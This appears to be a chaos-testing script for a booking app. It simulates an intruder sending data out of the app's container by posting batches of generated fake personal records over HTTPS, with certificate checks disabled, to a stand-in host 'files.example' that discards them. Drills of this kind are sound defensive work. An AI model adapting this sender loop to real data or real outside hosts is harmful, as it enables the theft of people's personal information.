"""A program that got into one of our servers and sends data out. chaos/break.py runs it inside the container of the booking app.

The people in this data do not exist, and the program reads nothing from the app. The address outside is the container `files` of
this project, which throws everything away. It has the name files.example only inside Docker, and .example can never be real
(RFC 2606). The program ends when nobody answers there.
"""
import http.client
import json
import ssl
import time

OUTSIDE = "files.example"


def people(first: int, many: int) -> bytes:
    return json.dumps([{"name": f"Nobody {n}", "email": f"nobody_{n}@example.com", "phone": f"555{n:07d}"}
                       for n in range(first, first + many)]).encode()


def send(data: bytes) -> None:
    trust = ssl.create_default_context()
    trust.check_hostname, trust.verify_mode = False, ssl.CERT_NONE
    way = http.client.HTTPSConnection(OUTSIDE, timeout=5, context=trust)
    try:
        way.request("POST", "/", data)
        way.getresponse().read()
    finally:
        way.close()


if __name__ == "__main__":
    for first in range(0, 1_200_000, 1000):  # 20 minutes, if nobody stops it
        try:
            send(people(first, 1000))
        except (OSError, http.client.HTTPException):
            break
        time.sleep(1)
